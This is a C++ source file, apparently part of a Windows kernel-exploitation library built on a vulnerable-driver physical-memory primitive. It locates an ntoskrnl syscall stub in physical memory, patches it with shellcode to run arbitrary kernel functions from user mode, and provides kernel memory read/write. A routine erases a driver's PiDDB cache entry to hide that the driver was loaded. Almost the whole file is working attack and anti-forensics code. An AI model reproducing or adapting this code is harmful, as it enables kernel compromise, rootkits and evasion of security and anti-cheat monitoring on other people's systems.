#include "vdm_ctx.hpp"
#include <algorithm>
#include <array>

namespace vdm
{
	namespace
	{
		std::array<bool, 32> BuildStubRelocMask(std::uint8_t* image, std::uint32_t target_rva)
		{
			std::array<bool, 32> mask{};
			if (!image)
				return mask;

			const auto* dos = reinterpret_cast<const IMAGE_DOS_HEADER*>(image);
			if (dos->e_magic != IMAGE_DOS_SIGNATURE || dos->e_lfanew <= 0)
				return mask;
			const auto* nt = reinterpret_cast<const IMAGE_NT_HEADERS64*>(image + dos->e_lfanew);
			if (nt->Signature != IMAGE_NT_SIGNATURE ||
				nt->OptionalHeader.Magic != IMAGE_NT_OPTIONAL_HDR64_MAGIC)
				return mask;

			const auto& reloc_dir = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC];
			if (!reloc_dir.VirtualAddress || !reloc_dir.Size)
				return mask;

			const std::uint32_t stub_end = target_rva + 32;
			std::uint32_t offset = 0;
			while (offset + sizeof(IMAGE_BASE_RELOCATION) <= reloc_dir.Size)
			{
				const auto* block = reinterpret_cast<const IMAGE_BASE_RELOCATION*>(
					image + reloc_dir.VirtualAddress + offset);
				if (!block->SizeOfBlock || block->SizeOfBlock < sizeof(IMAGE_BASE_RELOCATION) ||
					offset + block->SizeOfBlock > reloc_dir.Size)
					break;

				const std::uint32_t count = (block->SizeOfBlock - sizeof(IMAGE_BASE_RELOCATION)) / sizeof(std::uint16_t);
				const auto* items = reinterpret_cast<const std::uint16_t*>(block + 1);
				for (std::uint32_t i = 0; i < count; ++i)
				{
					const std::uint16_t type = items[i] >> 12;
					const std::uint32_t rva = block->VirtualAddress + (items[i] & 0x0FFFu);
					std::uint32_t width = 0;
					if (type == IMAGE_REL_BASED_DIR64)
						width = 8;
					else if (type == IMAGE_REL_BASED_HIGHLOW)
						width = 4;
					else
						continue;

					for (std::uint32_t b = 0; b < width; ++b)
					{
						if (rva + b >= target_rva && rva + b < stub_end)
							mask[(rva + b) - target_rva] = true;
					}
				}
				offset += block->SizeOfBlock;
			}
			return mask;
		}

		bool MatchesSyscallStub(const std::uint8_t* phys_stub, const std::uint8_t* disk_stub,
			const std::array<bool, 32>& reloc_mask)
		{
			if (std::memcmp(phys_stub, disk_stub, 32) == 0)
				return true;

			int non_reloc = 0;
			int matches = 0;
			for (int i = 0; i < 32; ++i)
			{
				if (reloc_mask[i])
					continue;
				++non_reloc;
				if (phys_stub[i] == disk_stub[i])
					++matches;
			}
			if (non_reloc == 0)
				return false;
			if (matches == non_reloc)
				return true;

			// Allow boot-time hotpatches on Intel/AMD (e.g., E8/E9 retpoline displacement,
			// SMAP stac/clac, or CET endbr64 prologue) while keeping false positives near zero.
			const bool first4_match =
				(reloc_mask[0] || phys_stub[0] == disk_stub[0]) &&
				(reloc_mask[1] || phys_stub[1] == disk_stub[1]) &&
				(reloc_mask[2] || phys_stub[2] == disk_stub[2]) &&
				(reloc_mask[3] || phys_stub[3] == disk_stub[3]);
			const bool has_endbr64 =
				phys_stub[0] == 0xF3 && phys_stub[1] == 0x0F &&
				phys_stub[2] == 0x1E && phys_stub[3] == 0xFA;

			return matches >= 22 && (first4_match || has_endbr64);
		}

		std::array<bool, 32> g_stub_reloc_mask{};
	}

	vdm_ctx::vdm_ctx()
	{
		// already found the syscall's physical page...
		if (vdm::syscall_address.load() && vdm::syscall_proc.load())
			return;

		if (!vdm::ntoskrnl)
		{
			char sys_dir[MAX_PATH]{};
			UINT len = GetSystemDirectoryA(sys_dir, MAX_PATH);
			std::string nt_path = (len > 0 && len < MAX_PATH)
				? (std::string(sys_dir, len) + "\\ntoskrnl.exe")
				: std::string("ntoskrnl.exe");
			vdm::ntoskrnl = reinterpret_cast<std::uint8_t*>(
				LoadLibraryExA(nt_path.c_str(), NULL, DONT_RESOLVE_DLL_REFERENCES));
		}
		if (!vdm::ntoskrnl)
			return;

		HMODULE ntdll_mod = GetModuleHandleA("ntdll.dll");
		if (!ntdll_mod) ntdll_mod = LoadLibraryA("ntdll.dll");
		if (!ntdll_mod) return;

		static constexpr const char* kCandidates[] = {
			"NtShutdownSystem",
			"NtDeleteAtom",
			"NtQueryInformationAtom",
			"NtAddAtom",
			"NtQueryDefaultLocale",
			"NtQuerySystemTime"
		};

		// Scan largest physical memory blocks first where ntoskrnl.exe is mapped,
		// and bound worker count so fragmented UEFI memory maps do not spawn 40+ threads.
		std::vector<std::pair<std::uintptr_t, std::size_t>> ranges(
			util::pmem_ranges.begin(), util::pmem_ranges.end());
		std::sort(ranges.begin(), ranges.end(),
			[](const auto& a, const auto& b) { return a.second > b.second; });

		const auto ps_get_pid = util::get_kmodule_export("ntoskrnl.exe", "PsGetCurrentProcessId");
		const DWORD self_pid = GetCurrentProcessId();

		for (const char* name : kCandidates)
		{
			const auto proc = GetProcAddress(ntdll_mod, name);
			const auto rva = static_cast<std::uint32_t>(reinterpret_cast<std::uintptr_t>(
				util::get_kmodule_export("ntoskrnl.exe", name, true)));
			if (!proc || !rva || (rva % PAGE_4KB) + 32 > PAGE_4KB)
				continue;

			vdm::syscall_address.store(nullptr);
			vdm::nt_rva = rva;
			vdm::nt_page_offset = rva % PAGE_4KB;
			vdm::syscall_proc.store(proc);
			g_stub_reloc_mask = BuildStubRelocMask(vdm::ntoskrnl, rva);

			// Fault PAGE-section candidates in via a worker thread so we avoid priming
			// the calling thread's L1i cache with unpatched bytes right before testing.
			if (std::strcmp(name, "NtShutdownSystem") != 0)
			{
				std::thread fault_thr([proc]() {
					reinterpret_cast<NTSTATUS(__fastcall*)(void*, void*)>(proc)(nullptr, nullptr);
				});
				fault_thr.join();
			}

			std::atomic<std::size_t> next_range{ 0 };
			const std::size_t worker_count = (std::min<std::size_t>)(8, ranges.size());
			std::vector<std::thread> search_threads;
			search_threads.reserve(worker_count);
			for (std::size_t w = 0; w < worker_count; ++w)
			{
				search_threads.emplace_back([this, &ranges, &next_range]() {
					while (!vdm::syscall_address.load())
					{
						const std::size_t idx = next_range.fetch_add(1);
						if (idx >= ranges.size())
							break;
						locate_syscall(ranges[idx].first, ranges[idx].second);
					}
				});
			}

			for (std::thread& search_thread : search_threads)
				search_thread.join();

			if (vdm::syscall_address.load())
			{
				if (!ps_get_pid)
					return;
				const auto got_pid = static_cast<DWORD>(reinterpret_cast<std::uintptr_t>(
					this->syscall<HANDLE(__stdcall*)()>(ps_get_pid)));
				if (got_pid == self_pid)
					return;
				vdm::syscall_address.store(nullptr);
			}
		}
		vdm::syscall_proc.store(nullptr);
	}

	bool vdm_ctx::rkm(void* dst, void* src, std::size_t size)
	{
		static const auto ntoskrnl_memcpy =
			util::get_kmodule_export("ntoskrnl.exe", "memcpy");
		if (!ntoskrnl_memcpy || !dst || !src || size == 0)
			return false;

		return this->syscall<decltype(&memcpy)>(
			ntoskrnl_memcpy, dst, src, size) != nullptr;
	}

	bool vdm_ctx::wkm(void* dst, void* src, std::size_t size)
	{
		static const auto ntoskrnl_memcpy =
			util::get_kmodule_export("ntoskrnl.exe", "memcpy");
		if (!ntoskrnl_memcpy || !dst || !src || size == 0)
			return false;

		return this->syscall<decltype(&memcpy)>(
			ntoskrnl_memcpy, dst, src, size) != nullptr;
	}

	void vdm_ctx::locate_syscall(std::uintptr_t address, std::uintptr_t length) const
	{
		if (nt_page_offset + 32 > PAGE_4KB)
			return;

		const auto page_data =
			reinterpret_cast<std::uint8_t*>(
				VirtualAlloc(
					nullptr,
					PAGE_4KB, MEM_COMMIT | MEM_RESERVE,
					PAGE_READWRITE
				));
		if (!page_data)
			return;

		for (auto page = 0ull; page < length; page += PAGE_4KB)
		{
			if (vdm::syscall_address.load())
				break;

			if (address + page < 0x100000ULL)
				continue;

			if (!read_phys(reinterpret_cast<void*>(address + page), page_data, PAGE_4KB))
				continue;

			// check the first 32 bytes of the syscall (relocation/hotpatch aware), then verify live execution.
			if (MatchesSyscallStub(page_data + nt_page_offset, ntoskrnl + nt_rva, g_stub_reloc_mask))
				if (valid_syscall(reinterpret_cast<void*>(address + page + nt_page_offset)))
					syscall_address.store(
						reinterpret_cast<void*>(
							address + page + nt_page_offset));
		}
		VirtualFree(page_data, 0, MEM_RELEASE);
	}

	bool vdm_ctx::valid_syscall(void* syscall_addr) const
	{
		static std::mutex syscall_mutex;
		syscall_mutex.lock();

		const auto proc = vdm::syscall_proc.load();
		if (!proc)
		{
			syscall_mutex.unlock();
			return false;
		}

		// 0:  48 31 c0    xor rax, rax
		// 3 : c3          ret
		std::uint8_t shellcode[] = { 0x48, 0x31, 0xC0, 0xC3 };
		std::uint8_t orig_bytes[sizeof shellcode];

		// save original bytes and install shellcode...
		if (!read_phys(syscall_addr, orig_bytes, sizeof orig_bytes))
		{
			syscall_mutex.unlock();
			return false;
		}
		if (!write_phys(syscall_addr, shellcode, sizeof shellcode))
		{
			syscall_mutex.unlock();
			return false;
		}
		std::uint8_t verify_bytes[sizeof shellcode]{};
		if (!read_phys(syscall_addr, verify_bytes, sizeof verify_bytes) ||
			memcmp(verify_bytes, shellcode, sizeof shellcode) != 0)
		{
			write_phys(syscall_addr, orig_bytes, sizeof orig_bytes);
			syscall_mutex.unlock();
			return false;
		}

		void* test_arg1 = (proc == GetProcAddress(GetModuleHandleA("ntdll.dll"), "NtShutdownSystem"))
			? reinterpret_cast<void*>(0x13371337ULL)
			: nullptr;
		auto result = reinterpret_cast<NTSTATUS(__fastcall*)(void*, void*)>(proc)(test_arg1, nullptr);
		if (result != STATUS_SUCCESS)
		{
			SwitchToThread();
			result = reinterpret_cast<NTSTATUS(__fastcall*)(void*, void*)>(proc)(test_arg1, nullptr);
		}
		write_phys(syscall_addr, orig_bytes, sizeof orig_bytes);
		syscall_mutex.unlock();
		return result == STATUS_SUCCESS;
	}

	bool vdm_ctx::clear_piddb_cache(const std::string& file_name, const std::uint32_t timestamp)
	{
		static const auto piddb_lock =
			util::memory::get_piddb_lock();

		static const auto piddb_table =
			util::memory::get_piddb_table();

		if (!piddb_lock || !piddb_table)
			return false;

		static const auto ex_acquire_resource =
			util::get_kernel_export(
				"ntoskrnl.exe",
				"ExAcquireResourceExclusiveLite"
			);

		static const auto lookup_element_table =
			util::get_kernel_export(
				"ntoskrnl.exe",
				"RtlLookupElementGenericTableAvl"
			);

		static const auto release_resource =
			util::get_kernel_export(
				"ntoskrnl.exe",
				"ExReleaseResourceLite"
			);

		static const auto delete_table_entry =
			util::get_kernel_export(
				"ntoskrnl.exe",
				"RtlDeleteElementGenericTableAvl"
			);

		if (!ex_acquire_resource || !lookup_element_table || !release_resource)
			return false;

		PiDDBCacheEntry cache_entry;
		const auto drv_name = std::wstring(file_name.begin(), file_name.end());
		cache_entry.time_stamp = timestamp;
		RtlInitUnicodeString(&cache_entry.driver_name, drv_name.data());

		using ExAcquireResourceExclusiveLite = BOOLEAN(__stdcall*)(void*, bool);
		using RtlLookupElementGenericTableAvl = PIDCacheobj * (__stdcall*) (void*, void*);
		using RtlDeleteElementGenericTableAvl = bool(__stdcall*)(void*, void*);
		using ExReleaseResourceLite = bool(__stdcall*)(void*);

		//
		// ExAcquireResourceExclusiveLite
		//
		if (!syscall<ExAcquireResourceExclusiveLite>(ex_acquire_resource, piddb_lock, true))
			return false;

		//
		// RtlLookupElementGenericTableAvl
		//
		PIDCacheobj* found_entry_ptr =
			syscall<RtlLookupElementGenericTableAvl>(
				lookup_element_table,
				piddb_table,
				reinterpret_cast<void*>(&cache_entry)
				);

		if (found_entry_ptr)
		{

			//
			// unlink entry.
			//
			PIDCacheobj found_entry = rkm<PIDCacheobj>((uintptr_t)found_entry_ptr);
			LIST_ENTRY NextEntry = rkm<LIST_ENTRY>((uintptr_t)found_entry.list.Flink);
			LIST_ENTRY PrevEntry = rkm<LIST_ENTRY>((uintptr_t)found_entry.list.Blink);

			PrevEntry.Flink = found_entry.list.Flink;
			NextEntry.Blink = found_entry.list.Blink;

			wkm<LIST_ENTRY>((uintptr_t)found_entry.list.Blink, PrevEntry);
			wkm<LIST_ENTRY>((uintptr_t)found_entry.list.Flink, NextEntry);

			//
			// delete entry.
			//
			syscall<RtlDeleteElementGenericTableAvl>(delete_table_entry, piddb_table, found_entry_ptr);

			//
			// ensure the entry is 0
			//
			auto result = syscall<RtlLookupElementGenericTableAvl>(
				lookup_element_table,
				piddb_table,
				reinterpret_cast<void*>(&cache_entry)
				);

			syscall<ExReleaseResourceLite>(release_resource, piddb_lock);
			return !result;
		}
		syscall<ExReleaseResourceLite>(release_resource, piddb_lock);
		return false;
	}
}